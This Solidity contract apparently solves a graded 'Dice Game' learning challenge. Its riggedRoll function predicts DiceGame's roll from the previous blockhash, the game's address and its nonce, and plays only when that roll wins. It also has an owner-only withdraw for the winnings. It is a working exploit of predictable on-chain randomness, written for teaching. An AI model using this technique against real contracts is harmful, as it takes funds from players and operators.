pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;
    uint256 public constant ROLL_COST = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// Predicts DiceGame's roll and only plays when the roll is a winner (0-5)
    function riggedRoll() external {
        if (address(this).balance < ROLL_COST) revert NotEnoughETH(ROLL_COST, address(this).balance);

        // Same formula as DiceGame.rollTheDice(); inside the same transaction every input is known
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Predicted roll:", roll);

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 balance = address(this).balance;
        if (_amount > balance) revert InsufficientBalance(_amount, balance);

        (bool sent, ) = _addr.call{ value: _amount }("");
        if (!sent) revert WithdrawFailed(_addr, _amount);
    }

    /// Receives faucet funding and the prize paid out by DiceGame
    receive() external payable {}
}
